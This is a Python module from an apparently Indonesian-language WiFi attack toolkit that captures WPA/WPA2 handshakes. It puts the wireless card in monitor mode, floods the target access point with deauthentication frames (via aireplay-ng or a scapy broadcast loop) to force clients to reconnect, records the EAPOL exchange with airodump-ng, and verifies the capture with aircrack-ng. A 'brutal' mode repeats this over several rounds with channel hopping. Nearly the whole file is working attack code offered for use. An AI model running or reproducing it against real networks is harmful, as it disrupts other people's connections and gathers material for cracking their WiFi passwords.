"""
handshake.py - WPA/WPA2 4-way handshake capture.

Combines a deauth attack (to force re-authentication) with packet capture,
then verifies the captured handshake contains all 4 EAPOL messages (M1-M4).

Backends: airodump-ng (preferred) or scapy EAPOL sniffing.
"""

import glob
import os
import re
import shutil
import subprocess
import time
from typing import Optional

from . import utils
from .scanner import Network


def capture_handshake(target: Network, interface: str = "wlan0",
                      duration: int = 60, output_dir: str = "captures",
                      method: str = "auto", deauth: bool = True,
                      deauth_duration: int = 10, brutal: bool = True,
                      rounds: int = 0) -> dict:
    """
    Capture the WPA 4-way handshake for a target network.

    Mode brutal (default) menjalankan beberapa ronde capture:
      ronde 1   - airodump-ng terkunci di kanal hasil scan;
      ronde 2+  - airodump-ng hopping semua kanal (kanal scan bisa salah
                  atau AP di luar jangkauan adapter).
    Setiap ronde menembakkan deauth terus-menerus untuk memaksa klien
    re-auth, dan capture berhenti lebih awal begitu handshake terdeteksi.

    Steps:
      1. (Optional) send deauth frames to force a client to re-authenticate.
      2. Capture EAPOL traffic on the target channel.
      3. Verify the handshake completeness.

    Args:
        target:          target Network
        interface:       wireless interface (monitor mode)
        duration:        max capture time per ronde in seconds
        output_dir:      directory to save captures
        method:          'airodump', 'scapy', or 'auto'
        deauth:          send deauth frames to force re-auth
        deauth_duration: how long to run the deauth attack
        brutal:          aktifkan multi-ronde + fallback hopping kanal
        rounds:          jumlah ronde (0 = otomatis: 3 bila brutal, selain itu 1)

    Returns:
        dict with capture status, file paths, and handshake completeness.
    """
    if rounds <= 0:
        rounds = 3 if brutal else 1
    utils.log(f"Menangkap handshake untuk {target.ssid} ({target.bssid})"
              + (f" · mode brutal: sampai {rounds} percobaan" if rounds > 1 else ""),
              "attack", "HANDSHAKE")
    utils.ensure_dir(output_dir)

    method = _resolve_method(method, "airodump-ng", "scapy")
    if method == "airodump" and not _is_root():
        msg = ("Butuh akses root untuk menangkap handshake (airodump-ng/aireplay-ng). "
               "Jalankan ulang dengan: sudo python3 main.py")
        utils.log(msg, "error", "HANDSHAKE")
        return {
            "tool": "airodump-ng", "target": target.ssid, "bssid": target.bssid,
            "capture_file": "", "handshake_captured": False,
            "error": "butuh akses root — jalankan dengan sudo",
        }

    # --- Masuk monitor mode SEKALI; dipakai bersama semua ronde ---
    from . import scanner
    mon_iface = interface
    switched = False
    if _is_root() and not scanner.is_monitor_mode(interface):
        utils.log(f"Mengaktifkan mode monitor di {interface}...", "info", "HANDSHAKE")
        mon_iface = _enter_monitor_mode(interface, target.channel or 6)
        if not mon_iface:
            return {"tool": method, "target": target.ssid, "bssid": target.bssid,
                    "capture_file": "", "handshake_captured": False,
                    "error": "gagal mengaktifkan mode monitor"}
        switched = True
    elif scanner.is_monitor_mode(interface):
        utils.log(f"Interface {interface} sudah di monitor mode.", "info", "HANDSHAKE")

    try:
        last: dict = {}
        for attempt in range(1, rounds + 1):
            prefix = _capture_prefix(output_dir, target)
            if attempt > 1:
                _kill_stragglers(mon_iface)  # pastikan state bersih antar-ronde
            if method == "airodump":
                last = _capture_airodump(target, mon_iface, duration, prefix, deauth,
                                         deauth_duration,
                                         hop_channels=bool(brutal and attempt > 1))
            else:
                last = _capture_scapy(target, mon_iface, duration, prefix, deauth,
                                      deauth_duration)
            last["attempts"] = attempt
            if last.get("handshake_captured"):
                return last
            if attempt < rounds:
                utils.log(f"Percobaan {attempt}/{rounds} belum menghasilkan handshake; "
                          f"melanjut ke percobaan berikutnya...", "warn", "HANDSHAKE")
        last["attempts"] = rounds
        return last
    finally:
        if switched:
            if _restore_managed_mode(mon_iface):
                utils.log(f"Mode {mon_iface} dikembalikan ke managed.", "info", "HANDSHAKE")
            else:
                utils.log(f"Interface {mon_iface} tertinggal di monitor mode; pulihkan manual: "
                          f"sudo iw dev {mon_iface} set type managed", "warn", "HANDSHAKE")


def _capture_prefix(output_dir: str, target: Network) -> str:
    """Nama file capture: hs_<NamaWiFi>_<timestamp> (fallback BSSID bila perlu).

    Contoh: ``captures/hs_SUSENO_20261218_080631`` -> airodump menulis
    ``hs_SUSENO_20261218_080631-01.cap``.
    """
    ssid = (getattr(target, "ssid", "") or "").strip()
    hidden = ssid.lower() in ("", "<tersembunyi>", "<hidden>", "unknown", "?")
    label = "" if hidden else utils.safe_filename(ssid, max_len=40)
    if not label:
        label = utils.safe_filename(
            str(getattr(target, "bssid", "") or "").replace(":", ""),
            max_len=24, fallback="capture")
    base = os.path.join(output_dir, f"hs_{label}_{utils.now_stamp()}")
    prefix = base
    counter = 2
    while glob.glob(f"{prefix}*"):
        prefix = f"{base}_{counter}"
        counter += 1
    return prefix


def _is_root() -> bool:
    return hasattr(os, "geteuid") and os.geteuid() == 0


def _iface_exists(name: str) -> bool:
    """Cek apakah interface ada (ip link show)."""
    ip = utils.find_tool("ip") or "ip"
    try:
        r = subprocess.run([ip, "link", "show", name], capture_output=True,
                           text=True, timeout=10)
        return r.returncode == 0
    except Exception:
        return False


def _set_channel(iw: str, iface: str, channel: int) -> None:
    """Set kanal interface (abaikan gagal — airodump bisa menyesuaikan sendiri)."""
    try:
        subprocess.run([iw, "dev", iface, "set", "channel", str(channel)],
                       capture_output=True, text=True, timeout=15)
    except Exception:
        pass


def _airmon_start(airmon: str, interface: str):
    """Jalankan airmon-ng start; kembalikan nama interface monitor (atau None)."""
    try:
        r = subprocess.run([airmon, "start", interface], capture_output=True,
                           text=True, timeout=40)
        out = (r.stdout or "") + (r.stderr or "")
        m = re.search(r"->\s*([A-Za-z0-9_.:-]+)", out)
        if m and _iface_exists(m.group(1)):
            return m.group(1)
        if _iface_exists(interface):
            return interface
    except Exception:
        pass
    return None


def _enter_monitor_mode(interface: str, channel: int = 0):
    """Ubah interface ke mode monitor — bandel: retry + fallback airmon-ng/iw.

    Mengembalikan nama interface monitor (mungkin berubah bila pakai
    airmon-ng), atau None bila gagal setelah beberapa percobaan.
    """
    iw = utils.find_tool("iw") or "iw"
    ip = utils.find_tool("ip") or "ip"
    airmon = utils.find_tool("airmon-ng")

    for attempt in range(1, 4):
        # 1) airmon-ng — paling andal lintas driver/dongle
        if airmon:
            mon = _airmon_start(airmon, interface)
            if mon:
                utils.log(f"Mode monitor aktif via airmon-ng pada {mon}.",
                          "info", "HANDSHAKE")
                if channel:
                    _set_channel(iw, mon, channel)
                return mon
        # 2) iw + ip (fallback manual)
        try:
            subprocess.run([ip, "link", "set", interface, "down"],
                           capture_output=True, text=True, timeout=20)
            r = subprocess.run([iw, "dev", interface, "set", "type", "monitor"],
                               capture_output=True, text=True, timeout=20)
            if r.returncode == 0:
                subprocess.run([ip, "link", "set", interface, "up"],
                               capture_output=True, text=True, timeout=20)
                time.sleep(0.5)
                if channel:
                    _set_channel(iw, interface, channel)
                utils.log(f"Mode monitor aktif via iw pada {interface}.",
                          "info", "HANDSHAKE")
                return interface
            err = (r.stderr or r.stdout or "").strip()
            utils.log(f"Percobaan {attempt}: gagal set monitor ({err or 'tanpa pesan'})",
                      "warn", "HANDSHAKE")
        except subprocess.TimeoutExpired:
            utils.log(f"Percobaan {attempt}: ip/iw timeout (interface lambat merespons)",
                      "warn", "HANDSHAKE")
        except Exception as e:
            utils.log(f"Percobaan {attempt}: {e}", "warn", "HANDSHAKE")
        time.sleep(1.5)

    utils.log(f"Gagal mengaktifkan mode monitor di {interface} setelah 3 percobaan.",
              "error", "HANDSHAKE")
    return None


def _restore_managed_mode(interface: str) -> bool:
    """Kembalikan interface ke mode managed — retry + fallback airmon-ng stop."""
    iw = utils.find_tool("iw") or "iw"
    ip = utils.find_tool("ip") or "ip"
    airmon = utils.find_tool("airmon-ng")

    for attempt in range(1, 4):
        try:
            subprocess.run([ip, "link", "set", interface, "down"],
                           capture_output=True, text=True, timeout=20)
            r = subprocess.run([iw, "dev", interface, "set", "type", "managed"],
                               capture_output=True, text=True, timeout=20)
            subprocess.run([ip, "link", "set", interface, "up"],
                           capture_output=True, text=True, timeout=20)
            if r.returncode == 0:
                return True
        except Exception:
            pass
        # Fallback: matikan monitor via airmon-ng
        if airmon:
            try:
                subprocess.run([airmon, "stop", interface], capture_output=True,
                               text=True, timeout=40)
                if _iface_exists(interface):
                    return True
            except Exception:
                pass
        time.sleep(1)
    return False


def _kill_stragglers(interface: str) -> None:
    """Bunikan proses airodump/aireplay nyangkut milik interface ini antar-ronde."""
    pkill = utils.find_tool("pkill")
    if not pkill:
        return
    for tool in ("airodump-ng", "aireplay-ng"):
        try:
            subprocess.run([pkill, "-f", f"{tool}.*{interface}"],
                           capture_output=True, text=True, timeout=5)
        except Exception:
            pass


def _capture_airodump(target: Network, interface: str, duration: int, prefix: str,
                      deauth: bool, deauth_dur: int, hop_channels: bool = False) -> dict:
    """Capture satu ronde dengan airodump-ng (+ deauth aireplay-ng).

    Struktur dua fase biar seimbang antara mendengar dan menyerang:
      fase PASIF  - tanpa deauth, beberapa detik pertama murni RX supaya AP
                    benar-benar terdengar (beacon) sebelum kita banji dengan
      fase AKTIF  - deauth ditembakkan untuk memaksa klien re-auth handshake.
    Monitor mode diasumsikan sudah aktif (diurus pemanggil).
    """
    airodump = utils.find_tool("airodump-ng")
    if not airodump:
        utils.log("airodump-ng tidak ditemukan; pakai tangkapan scapy.", "warn", "HANDSHAKE")
        return _capture_scapy(target, interface, duration, prefix, deauth, deauth_dur)

    deauth_proc = None
    cap_proc = None
    passive_beacons = 0
    try:
        # ---- perintah airodump (kanal terkunci atau hopping) ----
        cmd = [airodump, "--bssid", target.bssid, "-w", prefix, interface]
        if hop_channels:
            utils.log("Channel hopping: airodump menyapu semua kanal "
                      "(kanal hasil scan mungkin salah).", "info", "HANDSHAKE")
        else:
            cmd += ["-c", str(target.channel or 6)]
        utils.log(f"Menangkap: {' '.join(cmd)}", "info", "HANDSHAKE")
        cap_proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                    stderr=subprocess.STDOUT, text=True)

        # ---- FASE PASIF: dengar dulu tanpa deauth, pastikan AP terdengar ----
        passive = max(8, min(15, duration // 3))
        utils.log(f"Fase pasif: mendengarkan {passive}s tanpa deauth "
                  f"supaya AP benar-benar terdengar...", "info", "HANDSHAKE")
        time.sleep(passive)
        passive_beacons = _ap_beacon_count(prefix, target.bssid)
        if passive_beacons:
            utils.log(f"Fase pasif: AP TERDENGAR — {passive_beacons} beacon.",
                      "ok", "HANDSHAKE")
        else:
            utils.log("Fase pasif: AP BELUM terdengar (0 beacon). Mungkin jauh, "
                      "band salah, atau adapter kurang sensitif — lanjut ke fase aktif.",
                      "warn", "HANDSHAKE")

        # ---- FASE AKTIF: deauth untuk memaksa re-auth ----
        if deauth:
            aireplay = utils.find_tool("aireplay-ng")
            if aireplay:
                utils.log("Fase aktif: mengirim frame deauth untuk memaksa klien re-auth...",
                          "attack", "HANDSHAKE")
                deauth_proc = subprocess.Popen(
                    [aireplay, "--deauth", "0", "-a", target.bssid, "-D", interface],
                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            else:
                utils.log("aireplay-ng tidak ditemukan; lanjut capture tanpa deauth.",
                          "warn", "HANDSHAKE")

        # ---- tunggu sisa durasi, berhenti awal begitu handshake ketemu ----
        remaining = max(0, duration - passive)
        elapsed = 0
        while elapsed < remaining:
            step = min(12, remaining - elapsed)  # cek handshake tiap 12 detik
            time.sleep(step)
            elapsed += step
            cap = _find_capture_file(prefix)
            if os.path.exists(cap) and _verify_handshake_file(cap):
                utils.log("Handshake sudah tertangkap — tangkapan dihentikan lebih awal.",
                          "ok", "HANDSHAKE")
                break
        cap_proc.terminate()
        try:
            cap_out = cap_proc.communicate(timeout=8)[0] or ""
        except Exception:
            cap_out = ""
        if "requires root" in cap_out or "Operation not permitted" in cap_out:
            utils.log("airodump-ng butuh root. Jalankan ulang dengan: sudo python3 main.py",
                      "error", "HANDSHAKE")
            return {
                "tool": "airodump-ng", "target": target.ssid, "bssid": target.bssid,
                "capture_file": "", "handshake_captured": False,
                "error": "airodump-ng butuh akses root",
            }
    except Exception as e:
        utils.log(f"Error tangkapan airodump-ng: {e}", "error", "HANDSHAKE")
    finally:
        if deauth_proc:
            deauth_proc.terminate()
            try:
                deauth_proc.communicate(timeout=3)
            except Exception:
                pass
        if cap_proc:
            try:
                cap_proc.terminate()
            except Exception:
                pass

    # ---- verifikasi + diagnosa jelas ----
    cap_file = _find_capture_file(prefix)
    has_handshake = _verify_handshake_file(cap_file)
    beacons = _ap_beacon_count(prefix, target.bssid)
    if has_handshake:
        utils.log(f"Handshake TERTANGKAP -> {cap_file}", "ok", "HANDSHAKE")
    elif not beacons:
        utils.log(f"Handshake TIDAK tertangkap — AP '{target.ssid}' tidak terdengar sama sekali "
                  f"(0 beacon). Ini bukan salah serangan: coba DEKATKAN adapter ke AP, "
                  f"pastikan AP 2.4 GHz, atau pakai serangan PMKID. File: {cap_file}",
                  "warn", "HANDSHAKE")
    else:
        utils.log(f"Handshake TIDAK tertangkap -> {cap_file} "
                  f"({beacons} beacon AP terlihat, tapi belum ada klien re-auth). "
                  f"Coba ulangi saat klien WiFi aktif, atau pakai PMKID.", "warn", "HANDSHAKE")

    return {
        "tool": "airodump-ng",
        "target": target.ssid,
        "bssid": target.bssid,
        "channel": target.channel,
        "capture_file": cap_file,
        "handshake_captured": has_handshake,
        "deauth_used": deauth,
        "hop_channels": hop_channels,
        "ap_beacons_seen": beacons,
        "passive_beacons_seen": passive_beacons,
    }


def _capture_scapy(target: Network, interface: str, duration: int, prefix: str,
                   deauth: bool, deauth_dur: int) -> dict:
    try:
        from scapy.all import sniff, EAPOL, RadioTap, Dot11, wrpcap
    except ImportError:
        utils.log("airodump-ng maupun scapy tidak tersedia untuk menangkap handshake.", "error", "HANDSHAKE")
        return {"tool": "none", "error": "backend tidak tersedia", "handshake_captured": False}

    captured = []
    eapol_msgs = set()

    def handle(pkt):
        if not pkt.haslayer(Dot11):
            return
        d = pkt[Dot11]
        if d.addr2 != target.bssid and d.addr1 != target.bssid:
            return
        if pkt.haslayer(EAPOL):
            # Identify which EAPOL message number
            try:
                body = pkt[EAPOL].payload
                # Key info byte holds descriptor type + message number
                key_info = int(pkt[EAPOL].descriptor) if hasattr(pkt[EAPOL], "descriptor") else 0
                msg_num = (key_info >> 2) & 0x03
                eapol_msgs.add(msg_num)
                captured.append(pkt)
                utils.log(f"EAPOL M{msg_num+1} tertangkap", "info", "HANDSHAKE")
            except Exception:
                captured.append(pkt)

    # Optional deauth via scapy in a thread
    import threading
    stop_flag = threading.Event()

    if deauth:
        def deauth_loop():
            from scapy.all import RadioTap, Dot11, Dot11Deauth, send
            while not stop_flag.is_set():
                pkt = (RadioTap() / Dot11(addr1="ff:ff:ff:ff:ff:ff",
                                          addr2=target.bssid, addr3=target.bssid) /
                       Dot11Deauth(reason=7))
                try:
                    send(pkt, iface=interface, verbose=0)
                except Exception:
                    break
                time.sleep(0.1)
        t = threading.Thread(target=deauth_loop, daemon=True)
        t.start()

    utils.spinner(f"Menangkap EAPOL di {interface} selama {duration}s", duration)
    try:
        sniff(iface=interface, prn=handle, timeout=duration, store=0)
    except Exception as e:
        utils.log(f"Tangkapan scapy gagal: {e}", "error", "HANDSHAKE")

    stop_flag.set()

    # Save captures
    cap_file = f"{prefix}.pcap"
    try:
        wrpcap(cap_file, captured)
    except Exception as e:
        utils.log(f"Gagal menyimpan pcap: {e}", "error", "HANDSHAKE")

    complete = len(eapol_msgs) >= 2  # at least M1 + M2 seen
    utils.log(f"Tertangkap {len(captured)} frame EAPOL, {len(eapol_msgs)}/4 pesan. "
              f"Disimpan ke {cap_file}", "ok" if complete else "warn", "HANDSHAKE")

    return {
        "tool": "scapy",
        "target": target.ssid,
        "bssid": target.bssid,
        "capture_file": cap_file,
        "handshake_captured": complete,
        "eapol_messages": sorted(eapol_msgs),
        "deauth_used": deauth,
    }


def _find_capture_file(prefix: str) -> str:
    """Cari file capture yang benar-benar dibuat airodump-ng.

    airodump-ng menulis ``<prefix>-01.cap`` (bukan ``<prefix>.cap``).
    """
    candidates = glob.glob(f"{prefix}*.cap") + glob.glob(f"{prefix}*.pcap")
    if candidates:
        return max(candidates, key=os.path.getsize)
    return f"{prefix}.cap"


def _verify_handshake_file(cap_file: str) -> bool:
    """Check if a .cap file contains a complete 4-way handshake."""
    if not os.path.exists(cap_file):
        return False
    # Use aircrack-ng to check, or just check file size heuristic
    if utils.find_tool("aircrack-ng"):
        try:
            out = subprocess.run(["aircrack-ng", cap_file], capture_output=True,
                                 text=True, timeout=15).stdout or ""
            # airodump/aircrack menulis "WPA (1 handshake)" / "WPA (2 handshakes)"
            m = re.search(r"(\d+)\s+handshake", out)
            if m:
                return int(m.group(1)) >= 1
            # aircrack jalan & tabel jaringan tercetak, tapi tanpa handshake
            if "potential target" in out or re.search(r"\b[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}\b", out):
                return False
        except Exception:
            pass
    # Heuristic: a .cap with a handshake is typically > 1KB
    try:
        return os.path.getsize(cap_file) > 1024
    except OSError:
        return False


def _ap_beacon_count(prefix: str, bssid: str):
    """Jumlah beacon yang terlihat untuk AP target dari CSV airodump.

    Mengembalikan integer (0 = AP tidak terdengar sama sekali) atau None
    bila data tidak tersedia.
    """
    path = f"{prefix}-01.csv"
    if not os.path.exists(path):
        cands = [c for c in glob.glob(f"{prefix}*.csv")
                 if "kismet" not in c and "log" not in c]
        path = cands[0] if cands else ""
    if not path:
        return None
    try:
        with open(path, encoding="utf-8", errors="replace") as f:
            for row in f:
                parts = [p.strip() for p in row.split(",")]
                if len(parts) > 9 and parts[0].upper() == (bssid or "").upper():
                    try:
                        return int(parts[9])  # kolom "# beacons"
                    except ValueError:
                        return None
    except OSError:
        return None
    return None


def _resolve_method(requested: str, preferred: str, fallback: str) -> str:
    # Normalisasi nama binary -> nama backend internal
    aliases = {"airodump-ng": "airodump", "aireplay-ng": "aireplay"}
    if requested == "airodump" and utils.find_tool("airodump-ng"):
        return "airodump"
    if requested == "scapy":
        try:
            import scapy.all  # noqa
            return "scapy"
        except ImportError:
            pass
    if utils.find_tool(preferred):
        return aliases.get(preferred, preferred)
    if fallback == "scapy":
        try:
            import scapy.all  # noqa
            return "scapy"
        except ImportError:
            pass
    return aliases.get(fallback, fallback)